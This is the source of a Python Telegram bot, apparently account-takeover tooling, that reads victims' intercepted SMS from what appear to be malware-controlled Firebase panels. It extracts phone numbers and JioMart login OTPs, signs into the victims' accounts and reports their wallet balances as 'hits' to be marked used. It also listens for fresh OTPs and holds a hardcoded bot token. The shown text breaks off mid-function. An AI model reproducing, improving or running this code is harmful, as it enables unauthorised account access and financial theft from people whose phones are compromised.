#!/usr/bin/env python3
"""
JioMart Wallet & Auto-Firebase Standalone Telegram Bot
Combines Single Check (number + OTP) and Multiple Check (Firebase auto-OTP)
into a single-file, public-access Telegram bot ready for VPS hosting.

Run:
    pip install -r requirements.txt
    python bot.py
"""

import asyncio
from datetime import datetime, timedelta, timezone
import html
import logging
import os
import re
import secrets
import sys
import time
from urllib.parse import quote
from dataclasses import dataclass, field
from typing import Optional

import aiohttp
from aiohttp import web
import requests
from telegram import (
    BotCommand,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    Message,
    Update,
)
from telegram.constants import ParseMode
from telegram.error import BadRequest, RetryAfter
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

# ═══════════════════════════════════════════════════════════════
# 1. Configuration
# ═══════════════════════════════════════════════════════════════
BOT_TOKEN: str = os.getenv(
    "BOT_TOKEN",
    "9132302266:AAFYjpW-hzU30ufzE-pqAWNiP81Xe-tmKAM",
)

JM_BASE: str = "https://www.jiomart.com"
JM_PLATFORM: str = "685945f46c8c7aee3f3af605"
JM_SEND_OTP_URL: str = (
    f"{JM_BASE}/api/service/application/user/authentication/v1.0/otp/mobile/send"
    f"?platform={JM_PLATFORM}"
)
JM_VERIFY_OTP_URL: str = (
    f"{JM_BASE}/api/service/application/user/authentication/v1.0/otp/mobile/verify"
)
JM_WALLET_URL: str = (
    f"{JM_BASE}/ext/wallet/customer/fetchbalance?type=1&timeline=30&act_type=all"
)
JM_APP_TOKEN: str = "Njg1OTQ1ZjQ2YzhjN2FlZTNmM2FmNjA1OlRwS3c3d0Q5aA=="

JM_HEADERS: dict[str, str] = {
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "en-US,en;q=0.9",
    "Content-Type": "application/json",
    "User-Agent": (
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2_1 like Mac OS X) "
        "AppleWebKit/605.1.15 (KHTML, like Gecko) "
        "Version/17.2 Mobile/15E148 Safari/604.1"
    ),
    "Origin": JM_BASE,
    "X-Currency-Code": "INR",
    "Authorization": f"Bearer {JM_APP_TOKEN}",
}
JM_LOCATION_COOKIE: str = (
    '{"country":"INDIA","country_iso_code":"IN","city":"MUMBAI",'
    '"pincode":"400001","state":"MAHARASHTRA"}'
)

OTP_WAIT_SECS: int = int(os.getenv("OTP_WAIT_SECS", "30"))
OTP_POLL_SECS: float = float(os.getenv("OTP_POLL_SECS", "1.5"))
HIT_OTP_WAIT_SECS: int = int(os.getenv("HIT_OTP_WAIT_SECS", "15"))
HIT_OTP_POLL_SECS: float = float(os.getenv("HIT_OTP_POLL_SECS", "1.2"))
IST = timezone(timedelta(hours=5, minutes=30))
BATCH_CONCURRENCY: int = int(os.getenv("BATCH_CONCURRENCY", "3"))
MAX_BATCH_SIZE: int = int(os.getenv("MAX_BATCH_SIZE", "50"))
HTTP_TIMEOUT_SECS: int = 15

logging.basicConfig(
    format="%(asctime)s | %(levelname)-7s | %(name)s | %(message)s",
    level=logging.INFO,
)
logging.getLogger("httpx").setLevel(logging.WARNING)
logger = logging.getLogger("jiomart_bot")

# ═══════════════════════════════════════════════════════════════
# 2. Input Parsers & Validators
# ═══════════════════════════════════════════════════════════════
_URL_RE = re.compile(r"^https?://[^\s/$.?#].[^\s]*$", re.I)


@dataclass
class ParsePairsResult:
    pairs: list[tuple[str, str]]
    skipped_lines: list[str]


def parse_mobile(raw: str) -> tuple[Optional[str], Optional[str]]:
    """Validate and normalize an Indian 10-digit mobile number."""
    if not raw or not raw.strip():
        return None, "Please enter a 10-digit mobile number."

    digits = re.sub(r"[^\d]", "", raw.strip())
    if len(digits) == 12 and digits.startswith("91"):
        digits = digits[2:]
    elif len(digits) == 11 and digits.startswith("0"):
        digits = digits[1:]

    if len(digits) != 10:
        return None, (
            f"Expected a 10-digit mobile number, got {len(digits)} digits. "
            "Example: <code>9876543210</code>"
        )
    if digits[0] not in "6789":
        return None, "Indian mobile numbers must start with 6, 7, 8, or 9."
    if len(set(digits)) <= 2:
        return None, "That mobile number looks invalid (too few unique digits)."

    return digits, None


def parse_otp(raw: str) -> tuple[Optional[str], Optional[str]]:
    """Validate a 4-to-6 digit numeric OTP."""
    if not raw or not raw.strip():
        return None, "Please enter the OTP you received."

    cleaned = re.sub(r"\s+", "", raw.strip())
    if not cleaned.isdigit() or not (4 <= len(cleaned) <= 6):
        return None, "OTP must be 4 to 6 digits (numbers only). Example: <code>386868</code>"

    return cleaned, None


def is_valid_firebase_url(line: str) -> bool:
    return bool(_URL_RE.match(line.strip()))


def parse_firebase_pairs(text: str) -> ParsePairsResult:
    """
    Parse one or more (firebase_url, device_id) pairs.
    Supports blank-line separated blocks, consecutive lines, or inline space/comma pairs.
    """
    pairs: list[tuple[str, str]] = []
    skipped: list[str] = []

    raw_lines = [ln.strip() for ln in text.splitlines() if ln.strip()]
    i = 0
    while i < len(raw_lines):
        line = raw_lines[i]

        inline_parts = re.split(r"[\s,]+", line, maxsplit=1)
        if len(inline_parts) == 2 and is_valid_firebase_url(inline_parts[0]) and inline_parts[1].strip():
            url = inline_parts[0].rstrip("/")
            dev_id = inline_parts[1].strip()
            if not is_valid_firebase_url(dev_id):
                pairs.append((url, dev_id))
                i += 1
                continue

        if is_valid_firebase_url(line):
            url = line.rstrip("/")
            if i + 1 < len(raw_lines):
                next_line = raw_lines[i + 1]
                if not is_valid_firebase_url(next_line):
                    pairs.append((url, next_line))
                    i += 2
                    continue
                skipped.append(f"{url} (missing device ID)")
                i += 1
                continue
            skipped.append(f"{url} (missing device ID)")
            i += 1
            continue

        skipped.append(line)
        i += 1

    return ParsePairsResult(pairs=pairs, skipped_lines=skipped)


# ═══════════════════════════════════════════════════════════════
# 3. JioMart API Client
# ═══════════════════════════════════════════════════════════════
@dataclass
class SendOtpResult:
    ok: bool
    request_id: Optional[str] = None
    error: Optional[str] = None


@dataclass
class VerifyOtpResult:
    ok: bool
    jwt: Optional[str] = None
    error: Optional[str] = None
    can_retry_otp: bool = False


@dataclass
class BalanceResult:
    ok: bool
    wallet: float = 0.0
    promo: float = 0.0
    total: float = 0.0
    error: Optional[str] = None


def new_jm_session() -> requests.Session:
    s = requests.Session()
    s.headers.update(JM_HEADERS)
    s.cookies.set("app_location_details", JM_LOCATION_COOKIE, domain="www.jiomart.com")
    s.cookies.set("journey", "quick", domain="www.jiomart.com")
    return s


def _jwt_from_jar(s: requests.Session) -> Optional[str]:
    for c in s.cookies:
        if c.name == "f.session" and c.value:
            return c.value
    return None


def _jwt_from_body(body: dict) -> Optional[str]:
    for k in ("f_session", "session_token", "sessionToken", "access_token"):
        if isinstance(body.get(k), str) and body[k]:
            return body[k]
    for parent in ("data", "tokens", "session"):
        sub = body.get(parent)
        if isinstance(sub, dict):
            for k in ("f_session", "session_token", "sessionToken", "access_token"):
                if isinstance(sub.get(k), str) and sub[k]:
                    return sub[k]
    return None


def _extract_error(resp: requests.Response) -> str:
    try:
        data = resp.json()
        if isinstance(data, dict):
            for key in ("message", "error", "error_message", "detail", "msg"):
                val = data.get(key)
                if isinstance(val, str) and val.strip():
                    return f"HTTP {resp.status_code}: {val.strip()[:180]}"
    except Exception:
        pass
    snippet = (resp.text or "").strip()[:180]
    return f"HTTP {resp.status_code}: {snippet}" if snippet else f"HTTP {resp.status_code}"


def _send_otp_sync(session: requests.Session, mobile: str) -> SendOtpResult:
    try:
        r = session.post(
            JM_SEND_OTP_URL,
            json={"mobile": mobile, "country_code": "91", "action": "send"},
            timeout=HTTP_TIMEOUT_SECS,
        )
        if r.status_code != 200:
            return SendOtpResult(ok=False, error=_extract_error(r))
        data = r.json()
        req_id = data.get("request_id") if isinstance(data, dict) else None
        if not req_id:
            return SendOtpResult(ok=False, error="JioMart returned 200 but no request_id.")
        return SendOtpResult(ok=True, request_id=str(req_id))
    except requests.Timeout:
        return SendOtpResult(ok=False, error="JioMart send-OTP request timed out.")
    except Exception as exc:
        return SendOtpResult(ok=False, error=f"Network error ({type(exc).__name__}): {exc}")


def _verify_otp_sync(session: requests.Session, otp: str, request_id: str) -> VerifyOtpResult:
    try:
        r = session.post(
            JM_VERIFY_OTP_URL,
            json={"otp": otp, "request_id": request_id},
            timeout=HTTP_TIMEOUT_SECS,
        )
        if r.status_code != 200:
            can_retry = r.status_code in (400, 401, 403, 422)
            return VerifyOtpResult(ok=False, error=_extract_error(r), can_retry_otp=can_retry)

        jwt = _jwt_from_jar(session)
        body = {}
        try:
            parsed = r.json()
            if isinstance(parsed, dict):
                body = parsed
        except Exception:
            pass

        if not jwt:
            jwt = _jwt_from_body(body)
        if not jwt:
            return VerifyOtpResult(
                ok=False,
                error="OTP verified (HTTP 200) but JioMart returned no f.session token.",
                can_retry_otp=False,
            )
        return VerifyOtpResult(ok=True, jwt=jwt)
    except requests.Timeout:
        return VerifyOtpResult(ok=False, error="JioMart verify-OTP request timed out.", can_retry_otp=True)
    except Exception as exc:
        return VerifyOtpResult(ok=False, error=f"Network error ({type(exc).__name__}): {exc}")


def _fetch_balance_sync(session: requests.Session, jwt: str) -> BalanceResult:
    try:
        if not _jwt_from_jar(session):
            session.cookies.set("f.session", jwt, domain="www.jiomart.com")
        r = session.get(JM_WALLET_URL, timeout=HTTP_TIMEOUT_SECS)
        if r.status_code != 200:
            return BalanceResult(ok=False, error=_extract_error(r))
        data = r.json()
        bal = data.get("balance") if isinstance(data, dict) else None
        if not isinstance(bal, dict):
            return BalanceResult(ok=False, error="Wallet response missing balance object.")

        wallet = float(bal.get("walletAmount") or 0)
        promo = float(bal.get("promotionalAmount") or 0)
        total_raw = bal.get("totalAmount")
        total = float(total_raw) if total_raw is not None else (wallet + promo)
        return BalanceResult(ok=True, wallet=wallet, promo=promo, total=total)
    except requests.Timeout:
        return BalanceResult(ok=False, error="JioMart wallet request timed out.")
    except Exception as exc:
        return BalanceResult(ok=False, error=f"Network error ({type(exc).__name__}): {exc}")


async def jm_send_otp(session: requests.Session, mobile: str) -> SendOtpResult:
    return await asyncio.to_thread(_send_otp_sync, session, mobile)


async def jm_verify_otp(session: requests.Session, otp: str, request_id: str) -> VerifyOtpResult:
    return await asyncio.to_thread(_verify_otp_sync, session, otp, request_id)


async def jm_fetch_balance(session: requests.Session, jwt: str) -> BalanceResult:
    return await asyncio.to_thread(_fetch_balance_sync, session, jwt)


# ═══════════════════════════════════════════════════════════════
# 4. Async Firebase RTDB Client
# ═══════════════════════════════════════════════════════════════
JIOMART_OTP_RE = re.compile(
    r"\b(\d{4,6})\s+is\s+the\s+OTP\s+to\s+log\s+in\s+to\s+your\s+JioMart",
    re.I,
)
JIOMART_SENDER_RE = re.compile(r"JIOMRT", re.I)

PANEL_ROOTS = [
    {"path": "clients",                  "msg": "messages/{id}"},
    {"path": "registeredDevices",        "msg": "smsLogs/{id}"},
    {"path": "callForwarding",           "msg": "smsLogs/{id}"},
    {"path": "Verify_Device",            "msg": "messages/{id}"},
    {"path": "user_data",                "msg": "user_sms/{id}"},
    {"path": "All_Users/CallForwarding", "msg": "user_sms/{id}"},
    {"path": "users",                    "msg": "messages/{id}"},
    {"path": "devices",                  "msg": "messages/{id}"},
    {"path": "All_User/commands",        "msg": "messages/{id}"},
    {"path": "bookings",                 "msg": "messages/{id}"},
]
MSG_ROOTS = ["messages", "smsLogs", "user_sms", "deletedMessages"]

_SA = r"(?:Number|नंबर|Nambhar|नम्बर|No\.?|Num)"
PHONE_PATTERNS = [
    re.compile(rf"(?:Jio|JIO|Airtel|AIRTEL|Vi|VI|Vodafone|VODAFONE|Idea|IDEA|BSNL|MTNL|Docomo|Tata|Reliance|Telenor|Uninor|Videocon)\s+{_SA}\s*[:\-]?\s*([6-9][0-9]{{9}})", re.I),
    re.compile(rf"(?:नंबर|नम्बर)\s*[:\-]?\s*([6-9][0-9]{{9}})"),
    re.compile(rf"(?:your\s+)?(?:mobile|mob\.?|phone|contact|user|a\/c|ac)\s+(?:no\.?|number|num|नंबर)?\s*[\:\-\(\[]*\s*(\+?91[-\s]?[6-9][0-9]{{9}})", re.I),
    re.compile(rf"(?:your\s+)?(?:mobile|mob\.?|phone|contact|user|a\/c|ac)\s+(?:no\.?|number|num|नंबर)?\s*[\:\-\(\[]*\s*([6-9][0-9]{{9}})", re.I),
    re.compile(rf"Number\s*[:\-]?\s*([6-9][0-9]{{9}})", re.I),
    re.compile(rf"registered\s+(?:mobile\s+)?(?:number|no\.?)\s*[:\-]?\s*([6-9][0-9]{{9}})", re.I),
    re.compile(r"(\+91[-\s]?[6-9][0-9]{9})"),
    re.compile(r"(?:\b91)([6-9][0-9]{9})\b"),
    re.compile(r"(?<!\d)([6-9][0-9]{9})(?!\d)"),
]

_GENERIC_START = 6
_THIRD_PARTY_RE = re.compile(
    r"(?:missed\s+call|available\s+to\s+take\s+calls|call\s+rider|rider|delivery|"
    r"courier|driver|executive|helpline|customer\s*care|toll\s*free|support|"
    r"whatsapp|dial\s+\+?91|call\s+\+?91|contact\s+\+?91|spam|promo|offer|reward|loan|cashback)",
    re.I,
)
_OTHER_PERSON_RE = re.compile(
    r"(?:family\s+member|loved\s+one|your\s+friend|for\s+them|someone\s+you\s+know)",
    re.I,
)

_fb_sess: Optional[aiohttp.ClientSession] = None


async def fb_session() -> aiohttp.ClientSession:
    global _fb_sess
    if _fb_sess is None or _fb_sess.closed:
        _fb_sess = aiohttp.ClientSession(
            headers={"User-Agent": "Mozilla/5.0", "Accept": "application/json"},
            timeout=aiohttp.ClientTimeout(total=10),
            connector=aiohttp.TCPConnector(ssl=False, limit=60),
        )
    return _fb_sess


async def fb_close() -> None:
    global _fb_sess
    if _fb_sess and not _fb_sess.closed:
        try:
            await _fb_sess.close()
        except Exception:
            pass
        _fb_sess = None


async def fb_get(url: str, params: Optional[dict] = None, timeout: float = 8):
    s = await fb_session()
    try:
        async with s.get(url, params=params, timeout=aiohttp.ClientTimeout(total=timeout)) as r:
            if r.status == 200:
                return await r.json(content_type=None)
    except Exception:
        pass
    return None


def _valid_10(raw: str) -> Optional[str]:
    d = re.sub(r"[^\d]", "", raw)
    if len(d) == 10 and d[0] in "6789" and len(set(d)) > 2:
        return d
    if len(d) == 12 and d.startswith("91") and d[2] in "6789" and len(set(d[2:])) > 2:
        return d[2:]
    return None


def _match_pattern(pat: re.Pattern, idx: int, text: str) -> Optional[str]:
    m = pat.search(text)
    if not m or not m.group(1):
        return None
    if _OTHER_PERSON_RE.search(text):
        return None
    if idx >= _GENERIC_START and _THIRD_PARTY_RE.search(text):
        return None
    return _valid_10(m.group(1))


def extract_phone(text: str) -> Optional[str]:
    if not text:
        return None
    for idx, p in enumerate(PHONE_PATTERNS):
        d = _match_pattern(p, idx, text)
        if d:
            return d
    return None


def device_phone(dev: dict) -> Optional[str]:
    if not isinstance(dev, dict):
        return None
    for key in ("mobNo", "phone", "phoneNumber", "mobile", "cleanPhone", "cleanNumber", "rawNumber", "number", "sim"):
        mob = dev.get(key)
        if mob and isinstance(mob, (str, int)):
            s = str(mob).strip()
            if s not in ("—", "-", "", "None", "null", "undefined", "true", "false", "0"):
                c = re.sub(r"[^\d]", "", s)
                if len(c) == 10 and c[0] in "6789":
                    return c
                if len(c) == 12 and c.startswith("91") and c[2] in "6789":
                    return c[2:]
                if len(c) >= 10 and c[-10] in "6789":
                    return c[-10:]
    sims = dev.get("sims")
    if sims:
        lst = sims if isinstance(sims, list) else (list(sims.values()) if isinstance(sims, dict) else [])
        for s in lst:
            if isinstance(s, dict):
                for pk in ("phoneNumber", "number", "phone", "mobNo", "mobile"):
                    p = s.get(pk)
                    if p:
                        c = re.sub(r"[^\d]", "", str(p))
                        if len(c) == 10 and c[0] in "6789":
                            return c
                        if len(c) == 12 and c.startswith("91") and c[2] in "6789":
                            return c[2:]
                        if len(c) >= 10 and c[-10] in "6789":
                            return c[-10:]
    return None


def sms_list(node) -> list[dict]:
    if not node:
        return []
    if isinstance(node, dict):
        return [v for v in node.values() if isinstance(v, dict)]
    if isinstance(node, list):
        return [v for v in node if isinstance(v, dict)]
    return []


def msg_body(m: dict) -> str:
    return str(m.get("message") or m.get("body") or m.get("text") or "").strip()


async def locate_device(base_url: str, dev_id: str, abort_event: Optional[asyncio.Event] = None) -> dict:
    base = base_url.rstrip("/")
    out: dict = {"meta": None, "msg_path": None, "msg_node": None}

    for cfg in PANEL_ROOTS:
        if abort_event and abort_event.is_set():
            return out

        node = await fb_get(f"{base}/{cfg['path']}/{dev_id}.json")
        if isinstance(node, dict):
            out["meta"] = node
            msg_path = cfg["msg"].replace("{id}", dev_id)
            out["msg_path"] = msg_path
            out["msg_node"] = await fb_get(
                f"{base}/{msg_path}.json",
                params={"orderBy": '"$key"', "limitToLast": "50"},
            )
            return out

        container = await fb_get(f"{base}/{cfg['path']}.json")
        if isinstance(container, dict) and dev_id in container and isinstance(container[dev_id], dict):
            out["meta"] = container[dev_id]
            for mr in MSG_ROOTS:
                node_msg = await fb_get(
                    f"{base}/{mr}/{dev_id}.json",
                    params={"orderBy": '"$key"', "limitToLast": "50"},
                )
                if isinstance(node_msg, dict):
                    out["msg_path"] = f"{mr}/{dev_id}"
                    out["msg_node"] = node_msg
                    return out
            out["msg_path"] = cfg["msg"].replace("{id}", dev_id)
            out["msg_node"] = await fb_get(
                f"{base}/{out['msg_path']}.json",
                params={"orderBy": '"$key"', "limitToLast": "50"},
            )
            return out

    return out


async def find_phone(base_url: str, dev_id: str, meta: Optional[dict]) -> Optional[str]:
    if meta:
        p = device_phone(meta)
        if p:
            return p

    base = base_url.rstrip("/")
    for mr in MSG_ROOTS:
        node = await fb_get(
            f"{base}/{mr}/{dev_id}.json",
            params={"orderBy": '"$key"', "limitToLast": "150"},
        )
        msgs = sms_list(node)
        if not msgs:
            continue
        bodies = [msg_body(m) for m in reversed(msgs)]
        for idx, pat in enumerate(PHONE_PATTERNS):
            counts: dict[str, int] = {}
            for body in bodies:
                if not body:
                    continue
                p = _match_pattern(pat, idx, body)
                if p:
                    counts[p] = counts.get(p, 0) + 1
            if counts:
                return max(counts, key=counts.__getitem__)

    return extract_phone(dev_id)


def _msg_keys(node) -> set:
    return set(node.keys()) if isinstance(node, dict) else set()


async def snapshot_msg_keys(base_url: str, dev_id: str, msg_path: Optional[str]) -> tuple[Optional[str], set]:
    base = base_url.rstrip("/")
    if msg_path:
        existing = await fb_get(
            f"{base}/{msg_path}.json",
            params={"orderBy": '"$key"', "limitToLast": "20"},
        )
        return msg_path, _msg_keys(existing)

    for mr in MSG_ROOTS:
        existing = await fb_get(
            f"{base}/{mr}/{dev_id}.json",
            params={"orderBy": '"$key"', "limitToLast": "20"},
        )
        if isinstance(existing, dict):
            return f"{mr}/{dev_id}", _msg_keys(existing)

    return None, set()


def _find_otp_in_node(node, skip_keys: set) -> Optional[str]:
    if not isinstance(node, dict):
        return None
    for k, m in reversed(list(node.items())):
        if k in skip_keys or not isinstance(m, dict):
            continue
        body = msg_body(m)
        sender = str(m.get("sender") or m.get("from") or m.get("address") or "")
        if JIOMART_OTP_RE.search(body) or (JIOMART_SENDER_RE.search(sender) and JIOMART_OTP_RE.search(body)):
            mm = JIOMART_OTP_RE.search(body)
            if mm:
                return mm.group(1)
    return None


async def wait_for_otp(
    base_url: str,
    msg_path: str,
    before_keys: set,
    abort_event: Optional[asyncio.Event] = None,
) -> Optional[str]:
    base = base_url.rstrip("/")
    deadline = time.time() + OTP_WAIT_SECS
    while time.time() < deadline:
        if abort_event:
            if abort_event.is_set():
                return None
            try:
                await asyncio.wait_for(abort_event.wait(), timeout=OTP_POLL_SECS)
                return None
            except asyncio.TimeoutError:
                pass
        else:
            await asyncio.sleep(OTP_POLL_SECS)

        node = await fb_get(
            f"{base}/{msg_path}.json",
            params={"orderBy": '"$key"', "limitToLast": "20"},
        )
        otp = _find_otp_in_node(node, before_keys)
        if otp:
            return otp
    return None


_GENERIC_OTP_CTX_RE = re.compile(
    r"(?:otp|jiomart|jiopay|verification|verify|code|pin|passcode|login)",
    re.I,
)
_OTP_DIGITS_RE = re.compile(r"\b(\d{4,6})\b")


def _msg_timestamp(m: dict) -> float:
    for key in ("timestamp", "time", "ts", "date", "createdAt", "receivedAt"):
        val = m.get(key)
        if isinstance(val, (int, float)):
            return float(val) / 1000.0 if val > 1e12 else float(val)
        if isinstance(val, str) and val.strip().isdigit():
            num = float(val.strip())
            return num / 1000.0 if num > 1e12 else num
    return 0.0


def _find_latest_hit_otp(
    node,
    skip_keys: set,
    min_ts: float = 0.0,
) -> tuple[Optional[str], Optional[str]]:
    """
    Find the newest OTP message not in skip_keys, sorted by latest timestamp
    (and key order descending) so old messages are never returned.
    Returns (otp, msg_key).
    """
    if not isinstance(node, dict):
        return None, None

    candidates: list[tuple[float, int, str, dict]] = []
    for idx, (k, m) in enumerate(node.items()):
        if k in skip_keys or not isinstance(m, dict):
            continue
        ts = _msg_timestamp(m)
        if ts > 0 and min_ts > 0 and ts < (min_ts - 5.0):
            continue
        candidates.append((ts, idx, k, m))

    # Sort newest timestamp & newest insertion index first
    candidates.sort(key=lambda item: (item[0], item[1]), reverse=True)

    for _, _, k, m in candidates:
        body = msg_body(m)
        sender = str(m.get("sender") or m.get("from") or m.get("address") or "")
        mm = JIOMART_OTP_RE.search(body)
        if mm:
            return mm.group(1), k
        if JIOMART_SENDER_RE.search(sender) or _GENERIC_OTP_CTX_RE.search(body):
            dm = _OTP_DIGITS_RE.search(body)
            if dm:
                return dm.group(1), k

    return None, None


async def wait_for_hit_otp(
    base_url: str,
    msg_path: str,
    skip_keys: set,
    min_ts: float,
    abort_event: asyncio.Event,
    wait_secs: int = HIT_OTP_WAIT_SECS,
) -> tuple[Optional[str], Optional[str]]:
    """Poll Firebase for up to wait_secs for a new OTP after skip_keys/min_ts."""
    base = base_url.rstrip("/")
    # Immediate check first (catches OTP that arrived right before Refresh was clicked)
    node = await fb_get(
        f"{base}/{msg_path}.json",
        params={"orderBy": '"$key"', "limitToLast": "20"},
    )
    otp, msg_key = _find_latest_hit_otp(node, skip_keys, min_ts=min_ts)
    if otp:
        return otp, msg_key

    deadline = time.time() + wait_secs
    while time.time() < deadline:
        if abort_event.is_set():
            return None, None
        try:
            await asyncio.wait_for(abort_event.wait(), timeout=HIT_OTP_POLL_SECS)
            return None, None
        except asyncio.TimeoutError:
            pass

        node = await fb_get(
            f"{base}/{msg_path}.json",
            params={"orderBy": '"$key"', "limitToLast": "20"},
        )
        otp, msg_key = _find_latest_hit_otp(node, skip_keys, min_ts=min_ts)
        if otp:
            return otp, msg_key
    return None, None


# ═══════════════════════════════════════════════════════════════
# 5. Premium Animated Emojis, UI Formatters & Styled Keyboards
# ═══════════════════════════════════════════════════════════════
_PREMIUM_EMOJI_MAP: dict[str, str] = {
    "🔥": "5990239596955308193",
    "⬆️": "5213346941584286977",
    "⬆": "5213346941584286977",
    "🆕": "5352801244035444565",
    "🎉": "5300831396724516426",
    "🚀": "5301217900831481123",
    "🌸": "5422631931890137850",
    "✔️": "6080263490163973583",
    "✔": "6080263490163973583",
    "✅": "6246537187614005254",
    "♥️": "5893406892092297627",
    "❤️": "5893406892092297627",
    "💘": "5832411746534429224",
    "👋": "6041921818896372382",
    "🎭": "6032625495328165724",
    "👇": "6158961528843279205",
    "🔗": "5990023031819341856",
    "👤": "5884366771913233289",
    "🇬🇧": "5293993521026453119",
    "🇮🇳": "6129782715035163979",
    "🏡": "5938537205847822613",
    "❌": "5465334648525574077",
    "📖": "5258328383183396223",
    "📥": "6134303073624923261",
    "💬": "5445140257760639304",
    "🕒": "5778605968208170641",
    "⏰": "5778605968208170641",
    "✏️": "5300965502783365458",
    "✏": "5300965502783365458",
    "📷": "6030506650522096180",
    "⚠️": "5832617548482351233",
    "⚠": "5832617548482351233",
    "📅": "5891100675042974129",
    "💸": "5409078930659357770",
    "😀": "5832530897517154496",
    "🧾": "6334448145891592172",
    "🤑": "5474245013447679322",
    "📦": "5778672437122045013",
    "😴": "5353038274690573449",
    "🥇": "6320970383897926576",
    "🥈": "6192572461138057389",
    "🥉": "6192885190591780669",
    "📍": "5447187153274567373",
    "🔑": "5301242953375717524",
    "✍️": "5314628468061810034",
    "✍": "5314628468061810034",
    "♻️": "5803057229909202251",
    "♻": "5803057229909202251",
    "👁": "6037397706505195857",
    "🗑️": "5992276017044001388",
    "🗑": "5992276017044001388",
    "⭐️": "5438496463044752972",
    "⭐": "5438496463044752972",
    "🔍": "5444989577422993015",
    "⚡": "6087079590377820415",
    "👑": "6089003761496232797",
    "📊": "6093382540784046658",
    "📢": "6095891759462617671",
    "🌐": "6010388748829726066",
    "📱": "6087128656084210204",
    "⚙️": "6010355840790303830",
    "⚙": "6010355840790303830",
    "🛡️": "6086672466132865380",
    "🛡": "6086672466132865380",
    "🛑": "6010328889870522108",
    "🏷️": "5904544038643569182",
    "🏷": "5904544038643569182",
    "✨": "6010338729640596556",
    "📁": "5801041301109478774",
    "📜": "5926764846518376076",
    "🔁": "6008230201345971113",
    "🏁": "5460948786836687726",
    "🎯": "5228855127892327218",
    "🤖": "5431490770089560625",
}
_PREMIUM_EMOJI_RE = re.compile(
    "|".join(re.escape(k) for k in sorted(_PREMIUM_EMOJI_MAP.keys(), key=len, reverse=True))
)


def apply_premium_emojis(html_text: str) -> str:
    """Wrap matching emojis in <tg-emoji> tags for Telegram Premium-owned bots."""
    if not html_text or "<tg-emoji" in html_text:
        return html_text
    return _PREMIUM_EMOJI_RE.sub(
        lambda m: f'<tg-emoji emoji-id="{_PREMIUM_EMOJI_MAP[m.group(0)]}">{m.group(0)}</tg-emoji>',
        html_text,
    )


def styled_button(
    text: str,
    callback_data: Optional[str] = None,
    url: Optional[str] = None,
    style: Optional[str] = None,
) -> InlineKeyboardButton:
    """Create an InlineKeyboardButton with optional URL, color style, and custom animated icon."""
    api_kwargs: dict[str, str] = {}
    if style:
        api_kwargs["style"] = style
    m = _PREMIUM_EMOJI_RE.match(text.strip())
    if m:
        eid = _PREMIUM_EMOJI_MAP.get(m.group(0))
        if eid:
            api_kwargs["icon_custom_emoji_id"] = eid
    return InlineKeyboardButton(
        text=text,
        callback_data=callback_data,
        url=url,
        api_kwargs=api_kwargs or None,
    )


CB_MENU = "nav:menu"
CB_SINGLE_START = "mode:single"
CB_MULTI_START = "mode:multi"
CB_HELP = "nav:help"
CB_ABORT = "act:abort"
CB_RESEND_OTP = "single:resend_otp"
CB_CHANGE_NUM = "single:change_num"
CB_RETRY_SAME = "act:retry_same"
CB_HIT_LISTEN = "hit:listen"
CB_HIT_REFRESH = "hit:refresh"
CB_HIT_STOP = "hit:stop"
CB_HIT_TOGGLE = "hit:toggle"
CB_HIT_SMS = "hit:sms"


@dataclass
class HitCardState:
    hit_id: str
    idx: int
    total_count: int
    url: str
    dev_id: str
    msg_path: str
    phone: str
    login_otp: str
    wallet: float
    promo: float
    total: float
    login_skip_keys: set = field(default_factory=set)
    login_ts: float = 0.0
    is_done: bool = False
    listening: bool = False
    show_sms: bool = False
    sms_preview: Optional[str] = None
    latest_otp: Optional[str] = None
    latest_otp_time: Optional[str] = None
    listen_status: Optional[str] = None
    before_keys: Optional[set] = None
    listen_min_ts: float = 0.0
    listen_abort: Optional[asyncio.Event] = None


_HIT_CARDS: dict[str, HitCardState] = {}


def register_hit_card(card: HitCardState) -> None:
    _HIT_CARDS[card.hit_id] = card
    if len(_HIT_CARDS) > 500:
        oldest_key = next(iter(_HIT_CARDS))
        _HIT_CARDS.pop(oldest_key, None)


def hit_share_url(card: HitCardState) -> str:
    """Build a Telegram t.me/share/url link sharing only phone number + all 3 balance stats."""
    share_body = (
        f"📱 Number: {card.phone}\n"
        f"🤑 Total Balance: ₹{fmt_amt(card.total)}\n"
        f"💸 Wallet Cash: ₹{fmt_amt(card.wallet)}\n"
        f"⭐ Promo Cash: ₹{fmt_amt(card.promo)}"
    )
    return f"https://t.me/share/url?text={quote(share_body, safe='')}"


def hit_card_kb(card: HitCardState) -> InlineKeyboardMarkup:
    rows: list[list[InlineKeyboardButton]] = []
    if card.listening:
        rows.append([
            styled_button("🛑 Stop Listening", callback_data=f"{CB_HIT_STOP}:{card.hit_id}", style="danger"),
            styled_button("📢 Share Hit", url=hit_share_url(card), style="success"),
        ])
    else:
        rows.append([
            styled_button(f"🔑 Listen OTP ({HIT_OTP_WAIT_SECS}s)", callback_data=f"{CB_HIT_LISTEN}:{card.hit_id}", style="primary"),
            styled_button("📢 Share Hit", url=hit_share_url(card), style="success"),
        ])

    sms_btn_label = "📜 Hide OTPs" if card.show_sms else "📜 View New OTP"
    if card.is_done:
        toggle_btn = styled_button("🛑 Used (Unmark)", callback_data=f"{CB_HIT_TOGGLE}:{card.hit_id}", style="danger")
    else:
        toggle_btn = styled_button("✅ Mark Used", callback_data=f"{CB_HIT_TOGGLE}:{card.hit_id}", style="success")

    rows.append([
        styled_button(sms_btn_label, callback_data=f"{CB_HIT_SMS}:{card.hit_id}", style="primary"),
        toggle_btn,
    ])
    return InlineKeyboardMarkup(rows)


def render_hit_card(card: HitCardState) -> str:
    if card.is_done:
        header = f"🛑 <b>[{card.idx}/{card.total_count}] USED / DONE</b> ❌"
    else:
        header = f"👑 <b>[{card.idx}/{card.total_count}] BIG HIT</b> 🔥"

    lines = [
        header,
        "━━━━━━━━━━━━━━━━━━━━━━",
        f"🌐 Panel: {code(card.url)}",
        f"🏷️ Device: {code(card.dev_id)}",
        f"📱 Number: {code(card.phone)}",
        f"🔑 Login OTP: {code(card.login_otp)}",
        "━━━━━━━━━━━━━━━━━━━━━━",
        f"🤑 Total Balance: ₹{code(fmt_amt(card.total))}",
        f"💸 Wallet Cash: ₹{code(fmt_amt(card.wallet))}",
        f"⭐ Promo Cash: ₹{code(fmt_amt(card.promo))}",
    ]

